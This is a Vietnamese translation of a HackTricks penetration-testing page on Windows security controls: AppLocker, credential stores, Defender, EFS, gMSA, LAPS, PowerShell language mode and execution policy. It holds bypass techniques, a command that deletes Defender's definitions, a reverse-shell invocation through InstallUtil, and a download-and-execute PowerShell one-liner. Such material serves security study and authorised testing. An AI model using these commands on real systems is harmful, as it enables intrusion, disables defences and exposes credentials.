# <span class="translation-source-anchor" id="windows-security-controls"></span>Các biện pháp kiểm soát bảo mật của Windows

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Chính sách AppLocker

Danh sách cho phép ứng dụng là danh sách các ứng dụng phần mềm hoặc tệp thực thi đã được phê duyệt, được phép tồn tại và chạy trên hệ thống. Mục tiêu là bảo vệ môi trường khỏi phần mềm độc hại và phần mềm chưa được phê duyệt, không phù hợp với nhu cầu kinh doanh cụ thể của tổ chức.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) là **giải pháp lập danh sách cho phép ứng dụng** của Microsoft, cung cấp cho quản trị viên hệ thống quyền kiểm soát **những ứng dụng và tệp nào người dùng có thể chạy**. Công cụ này cung cấp **khả năng kiểm soát chi tiết** đối với các tệp thực thi, tập lệnh, tệp cài đặt Windows, DLL, ứng dụng đóng gói và trình cài đặt ứng dụng đóng gói.\
Các tổ chức thường **chặn cmd.exe và PowerShell.exe** cũng như quyền ghi vào một số thư mục, **nhưng tất cả những biện pháp này đều có thể bị vượt qua**.

### <span class="translation-source-anchor" id="check"></span>Kiểm tra

Kiểm tra các tệp/phần mở rộng nằm trong danh sách đen/danh sách cho phép:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` đánh giá các tệp cần kiểm tra đối với một danh tính cụ thể theo chính sách AppLocker. Hãy kiểm tra tài khoản có mã thông báo sẽ thực thi tải trọng, vì các quy tắc có thể nhắm đến người dùng hoặc nhóm; `Get-AppLockerFileInformation` cũng hữu ích để kiểm tra đường dẫn, hàm băm và siêu dữ liệu nhà phát hành mà các quy tắc có thể khớp.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Trước khi xem kết quả kiểm tra bị từ chối là một lệnh chặn đã được thực thi, hãy kiểm tra **chế độ thực thi có hiệu lực của tập hợp quy tắc đó** và dịch vụ Application Identity. `AuditOnly` đánh giá các quy tắc nhưng vẫn cho phép thực thi, trong khi `NotConfigured` không tương đương với trạng thái tắt khi tập hợp đó có chứa quy tắc.<sup>[[7]](#references)</sup> Dịch vụ `AppIDSvc` đã dừng sẽ ngăn AppLocker thực thi chính sách.<sup>[[9]](#references)</sup> Những bước kiểm tra này giúp phân biệt một trường hợp vượt qua thực sự với một chính sách chưa từng chặn tệp đó.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Để kiểm tra thực thi có kiểm soát, hãy đối chiếu nhật ký sự kiện AppLocker: **8003/8006** có nghĩa là EXE/DLL hoặc tập lệnh/MSI lẽ ra đã bị chặn trong chế độ kiểm tra; **8004/8007** có nghĩa là chúng đã thực sự bị chặn. Hãy kiểm tra cùng loại tệp và danh tính như trong đường dẫn thực thi dự kiến.<sup>[[8]](#references)</sup>

Đường dẫn registry này chứa các cấu hình và chính sách do AppLocker áp dụng, giúp bạn xem lại bộ quy tắc hiện đang được thực thi trên hệ thống:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Vượt qua

- Các **thư mục có thể ghi** hữu ích để vượt qua chính sách AppLocker: Nếu AppLocker cho phép chạy bất kỳ thứ gì bên trong `C:\Windows\System32` hoặc `C:\Windows`, bạn có thể sử dụng các **thư mục có thể ghi** để **vượt qua chính sách này**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Các tệp nhị phân [**"LOLBAS's"**](https://lolbas-project.github.io/) thường được **tin cậy** cũng có thể hữu ích để vượt qua AppLocker.
- **Các quy tắc viết sơ sài cũng có thể bị vượt qua**
  - Ví dụ, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, bạn có thể tạo một **`allowed` thư mục có tên** ở bất kỳ đâu và thư mục đó sẽ được cho phép.
  - Các tổ chức cũng thường tập trung vào việc **chặn tệp thực thi `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, nhưng lại quên mất **các vị trí khác** chứa [**tệp thực thi PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), chẳng hạn như `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` hoặc `PowerShell_ISE.exe`.
- **Việc thực thi DLL rất hiếm khi được bật** do có thể làm tăng tải cho hệ thống và cần nhiều thử nghiệm để đảm bảo không có gì bị hỏng. Vì vậy, dùng **DLL làm cửa hậu sẽ giúp vượt qua AppLocker**.
- Bạn có thể dùng [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) hoặc [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) để **thực thi mã Powershell** trong bất kỳ tiến trình nào và vượt qua AppLocker. Để biết thêm thông tin, hãy xem: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Lưu trữ thông tin xác thực

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Trình quản lý tài khoản bảo mật (SAM)

Thông tin xác thực cục bộ nằm trong tệp này; mật khẩu được lưu dưới dạng mã băm.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Cơ quan bảo mật cục bộ (LSA) - LSASS

**Thông tin xác thực** (đã băm) được **lưu** trong **bộ nhớ** của hệ thống con này vì mục đích Đăng nhập một lần (SSO).\
**LSA** quản lý **chính sách bảo mật** cục bộ (chính sách mật khẩu, quyền của người dùng...), **xác thực**, **mã thông báo truy cập**...\
LSA sẽ **kiểm tra** thông tin xác thực được cung cấp trong tệp **SAM** (đối với đăng nhập cục bộ) và **liên lạc** với **bộ điều khiển miền** để xác thực người dùng miền.

**Thông tin xác thực** được **lưu** bên trong **tiến trình LSASS**: vé Kerberos, hàm băm NT và LM, mật khẩu dễ giải mã.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Bí mật LSA

LSA có thể lưu một số thông tin xác thực trên đĩa:

- Mật khẩu của tài khoản máy tính trong Active Directory (khi không thể kết nối với bộ điều khiển miền).
- Mật khẩu của các tài khoản dịch vụ Windows
- Mật khẩu cho các tác vụ đã lên lịch
- Khác (mật khẩu của ứng dụng IIS...)

### NTDS.dit

Đây là cơ sở dữ liệu của Active Directory. Nó chỉ có trên các Bộ điều khiển miền.

## <span class="translation-source-anchor" id="defender"></span>Bộ bảo vệ

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) là phần mềm diệt vi-rút có sẵn trong Windows 10, Windows 11 và các phiên bản Windows Server. Nó **chặn** các công cụ kiểm thử xâm nhập phổ biến như **`WinPEAS`**. Tuy nhiên, vẫn có cách để **vượt qua các biện pháp bảo vệ này**.

### <span class="translation-source-anchor" id="check-1"></span>Kiểm tra

Để kiểm tra **trạng thái** của **Defender** , bạn có thể chạy lệnh ghép ngắn PS **`Get-MpComputerStatus`** (kiểm tra giá trị của **`RealTimeProtectionEnabled`** để biết tính năng này có đang hoạt động hay không):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Để liệt kê thông tin, bạn cũng có thể chạy:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Hệ thống tệp mã hóa (EFS)

EFS bảo vệ tệp bằng cách mã hóa, sử dụng một **khóa đối xứng** gọi là **Khóa mã hóa tệp (FEK)**. Khóa này được mã hóa bằng **khóa công khai** của người dùng và lưu trong siêu dữ liệu NTFS `$EFS` của tệp (`$LOGGED_UTILITY_STREAM`), **không phải** trong luồng dữ liệu thay thế `$DATA` thông thường.<sup>[[10]](#references)</sup> Khi cần giải mã, **khóa riêng tư** tương ứng của chứng chỉ số của người dùng sẽ giải bọc FEK. Tác nhân khôi phục dữ liệu (DRA) đã cấu hình có một bản sao FEK được mã hóa riêng trong Trường khôi phục dữ liệu.<sup>[[13]](#references)</sup>

**Các tình huống giải mã không do người dùng khởi tạo** bao gồm:

- Khi tệp hoặc thư mục được chuyển sang hệ thống tệp không dùng EFS, chẳng hạn như [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), chúng sẽ tự động được giải mã.
- Các tệp đã mã hóa được gửi qua mạng bằng giao thức SMB/CIFS sẽ được giải mã trước khi truyền.

Phương thức mã hóa này cho phép chủ sở hữu **truy cập minh bạch** vào các tệp đã mã hóa. Tuy nhiên, chỉ thay đổi mật khẩu của chủ sở hữu rồi đăng nhập sẽ không thể giải mã chúng.

**Điểm chính cần ghi nhớ**:

- EFS sử dụng FEK đối xứng, được mã hóa bằng khóa công khai của người dùng.
- Việc giải mã sử dụng khóa riêng tư của người dùng để truy cập FEK.
- Tệp được tự động giải mã trong một số trường hợp cụ thể, chẳng hạn như khi sao chép sang FAT32 hoặc truyền qua mạng.
- Chủ sở hữu có thể truy cập các tệp đã mã hóa mà không cần thực hiện thêm bước nào.

### <span class="translation-source-anchor" id="check-efs-info"></span>Kiểm tra thông tin EFS

Đừng suy luận rằng đang dùng EFS chỉ từ `%APPDATA%\Microsoft\Protect`: thư mục này lưu trữ khóa chính DPAPI cho nhiều tính năng của Windows.<sup>[[19]](#references)</sup> Thay vào đó, hãy kiểm tra tệp được mã hóa bằng `cipher /c "C:\path\file"` để liệt kê chứng chỉ của người dùng và chứng chỉ khôi phục. `cipher /e` và `cipher /d` mã hóa và giải mã tệp cho một chủ thể có khóa riêng tư tương ứng.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Giải mã tệp EFS

Nếu `cipher /c` liệt kê chứng chỉ khôi phục và bạn có **khóa riêng tư DRA tương ứng** trong tệp PFX, hãy nhập tệp PFX đó vào kho chứng chỉ của người dùng hiện tại, sau đó giải mã tệp.<sup>[[11]](#references)[[12]](#references)</sup> Chứng chỉ DRA mới tạo không thể giải mã các tệp cũ: khóa công khai của chứng chỉ đó phải được đưa vào tệp ngay từ lúc mã hóa. Quyền truy cập ACL NTFS hoặc chỉ riêng việc đặt lại mật khẩu tài khoản không cung cấp khóa riêng tư cần thiết.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Trở thành Authority System

Phương pháp này yêu cầu **người dùng mục tiêu** phải **đang chạy** một **tiến trình** trên máy chủ. Nếu vậy, từ một phiên `meterpreter`, bạn có thể mạo danh mã thông báo tiến trình của người dùng (`impersonate_token` từ `incognito`). Ngoài ra, bạn có thể `migrate` vào tiến trình của người dùng.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Biết mật khẩu của người dùng

Mimikatz có thể nhập chứng chỉ và khóa riêng của người dùng, sau đó dùng chúng để giải mã các tệp được EFS bảo vệ.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Tài khoản dịch vụ được quản lý theo nhóm (gMSA)

Microsoft phát triển **Tài khoản dịch vụ được quản lý theo nhóm (gMSA)** nhằm đơn giản hóa việc quản lý tài khoản dịch vụ trong cơ sở hạ tầng CNTT. Không giống các tài khoản dịch vụ truyền thống thường bật tùy chọn "**Mật khẩu không bao giờ hết hạn**", gMSA cung cấp giải pháp an toàn và dễ quản lý hơn:

- **Quản lý mật khẩu tự động**: gMSA sử dụng mật khẩu phức tạp dài 240 byte, thường được luân phiên 30 ngày một lần. Bộ điều khiển miền tạo mật khẩu này bằng vật liệu khóa KDS, loại bỏ nhu cầu cập nhật mật khẩu thủ công.<sup>[[16]](#references)[[20]](#references)</sup>
- **Tăng cường bảo mật**: Các tài khoản này không bị khóa và không thể dùng để đăng nhập tương tác, giúp tăng cường bảo mật.
- **Hỗ trợ nhiều máy chủ**: gMSA có thể được chia sẻ trên nhiều máy chủ, rất phù hợp với các dịch vụ chạy trên nhiều máy chủ.
- **Khả năng chạy tác vụ theo lịch**: Khác với tài khoản dịch vụ được quản lý, gMSA hỗ trợ chạy các tác vụ theo lịch.
- **Quản lý SPN đơn giản hơn**: Hệ thống tự động cập nhật Tên Chủ thể Dịch vụ (SPN) khi thông tin sAMaccount hoặc tên DNS của máy tính thay đổi, giúp đơn giản hóa việc quản lý SPN.

Bộ điều khiển miền tạo thuộc tính LDAP _**msDS-ManagedPassword**_ khi đọc từ vật liệu mật khẩu được tạo ra từ KDS; giá trị này không phải là mật khẩu được lưu trữ độc lập. Thông thường, mật khẩu thay đổi 30 ngày một lần.<sup>[[20]](#references)</sup> Giá trị [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) được trả về **không phải là mật khẩu đã mã hóa**: trường `CurrentPassword` của nó chứa mật khẩu dạng văn bản thuần.<sup>[[14]](#references)</sup> Quyền truy cập được kiểm tra dựa trên `msDS-GroupMSAMembership`, vì vậy mọi principal được cấp quyền truy xuất đều thuộc phạm vi này, không chỉ quản trị viên hoặc máy chủ chạy dịch vụ.<sup>[[15]](#references)</sup> Kết nối LDAP phải bảo đảm tính bảo mật, chẳng hạn bằng LDAPS hoặc cơ chế đóng gói SASL.<sup>[[20]](#references)</sup>

Để tìm hiểu cách suy ra mật khẩu ngoại tuyến sau khi lộ khóa gốc KDS, xem [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Bạn có thể đọc mật khẩu này bằng [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader):

```
/GMSAPasswordReader --AccountName jkohler
```

[**Tìm hiểu thêm trong bài đăng này**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Ngoài ra, hãy xem [trang web này](https://cube0x0.github.io/Relaying-for-gMSA/) để biết cách thực hiện **tấn công chuyển tiếp NTLM** nhằm **đọc** **mật khẩu** của **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Khi liệt kê, hãy phân biệt **Microsoft LAPS cũ** với phiên bản **Windows LAPS** tích hợp sẵn. Windows LAPS được phát hành trong các bản cập nhật Windows ngày 11 tháng 4 năm 2023 và có thể sao lưu mật khẩu quản trị viên cục bộ được quản lý vào **Windows Server Active Directory** hoặc **Microsoft Entra ID**. Trong các môi trường triển khai dựa trên AD, tính năng này còn có thể mã hóa mật khẩu, lưu giữ lịch sử mật khẩu đã mã hóa và quản lý mật khẩu DSRM của bộ điều khiển miền. Gói MSI cũ có thể tải xuống đã lỗi thời trên các phiên bản Windows mới hơn, dù Windows LAPS vẫn có thể hoạt động ở chế độ mô phỏng tương thích cũ.<sup>[[6]](#references)</sup>

Vì Microsoft LAPS đời cũ và Windows LAPS là hai cách triển khai riêng biệt, hãy xác định phiên bản nào đang được triển khai trước khi áp dụng các cuộc tấn công nhắm vào thuộc tính hoặc cmdlet cụ thể. Trang được liên kết trình bày cách phát hiện, liệt kê ACL, truy xuất, thao túng thời hạn hết hạn và khôi phục ngoại tuyến mà không lặp lại các quy trình đó ở đây.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Chế độ ngôn ngữ bị hạn chế của PS

PowerShell [**Chế độ ngôn ngữ bị hạn chế**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **khóa nhiều tính năng** cần thiết để sử dụng PowerShell hiệu quả, chẳng hạn như chặn các đối tượng COM, chỉ cho phép các kiểu .NET được phê duyệt, quy trình làm việc dựa trên XAML, lớp PowerShell và nhiều tính năng khác.

### <span class="translation-source-anchor" id="check-2"></span>**Kiểm tra**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Vượt qua

`powershell.exe -Version 2` là cách hạ cấp cũ, chỉ áp dụng trên các máy chủ đã cài đặt tùy chọn bộ máy PowerShell 2. Tính năng này không còn được tích hợp trong Windows 11 24H2 hoặc Windows Server 2025 đã cập nhật; đừng xem đây là cách vượt qua CLM hiện hành.<sup>[[17]](#references)</sup> Khi có kiểm soát ứng dụng, PowerShell chạy mã không đáng tin cậy ở Chế độ ngôn ngữ hạn chế, trong khi các tập lệnh được chính sách tin cậy có thể chạy ở Chế độ ngôn ngữ đầy đủ.<sup>[[18]](#references)</sup>

Với các cấu hình cũ hơn, bạn có thể sử dụng [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Để biên dịch, bạn có thể cần** **phải** _**Thêm tham chiếu**_ -> _Duyệt_ ->_Duyệt_ -> thêm `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` và **chuyển dự án sang .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Vượt qua trực tiếp:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell ngược:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Bạn có thể dùng [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) hoặc [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) để **thực thi mã Powershell** trong bất kỳ tiến trình nào và vượt qua chế độ bị hạn chế. Để biết thêm thông tin, hãy xem: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Chính sách thực thi PS

Theo mặc định, chính sách được đặt thành **bị hạn chế.** Các cách chính để vượt qua chính sách này:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Bạn có thể tìm thêm [tại đây](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Giao diện Nhà cung cấp Hỗ trợ Bảo mật (SSPI)

Đây là API có thể dùng để xác thực người dùng.

SSPI chịu trách nhiệm tìm giao thức phù hợp cho hai máy muốn giao tiếp với nhau. Phương thức được ưu tiên cho việc này là Kerberos. Sau đó, SSPI sẽ thương lượng giao thức xác thực nào sẽ được sử dụng; các giao thức xác thực này được gọi là Nhà cung cấp Hỗ trợ Bảo mật (SSP), được lưu trữ trên mỗi máy Windows dưới dạng DLL và cả hai máy phải hỗ trợ cùng một giao thức thì mới có thể giao tiếp.

### <span class="translation-source-anchor" id="main-ssps"></span>Các SSP chính

- **Kerberos**: Lựa chọn ưu tiên
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** và **NTLMv2**: Vì lý do tương thích
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Máy chủ web và LDAP, mật khẩu ở dạng mã băm MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL và TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Được dùng để thương lượng giao thức cần sử dụng (Kerberos hoặc NTLM; mặc định là Kerberos)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Quá trình thương lượng có thể đưa ra nhiều phương thức hoặc chỉ một phương thức.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Kiểm soát Tài khoản Người dùng

[Kiểm soát Tài khoản Người dùng (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) là một tính năng cho phép **hiển thị lời nhắc xác nhận đối với các hoạt động cần quyền nâng cao**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Bỏ qua AppLocker và chế độ ngôn ngữ bị giới hạn của PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [cách giải mã tệp EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Chuyển tiếp xác thực cho gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 cách bỏ qua chính sách thực thi PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Sử dụng các lệnh ghép ngắn Windows PowerShell của AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Tổng quan về Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Làm việc với các quy tắc AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Sử dụng Trình xem sự kiện với AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [Các quy trình và tương tác của AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Luồng tệp (hệ thống tệp cục bộ)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Lệnh Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Lệnh Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Sao lưu khóa riêng EFS của tác nhân khôi phục](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Thuộc tính ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Tài khoản dịch vụ được quản lý nhóm an toàn](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Các tính năng bị loại bỏ khỏi Windows client](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Dùng App Control để bảo mật PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Sự kiện 4693 và khóa chính DPAPI](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Cấu trúc msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
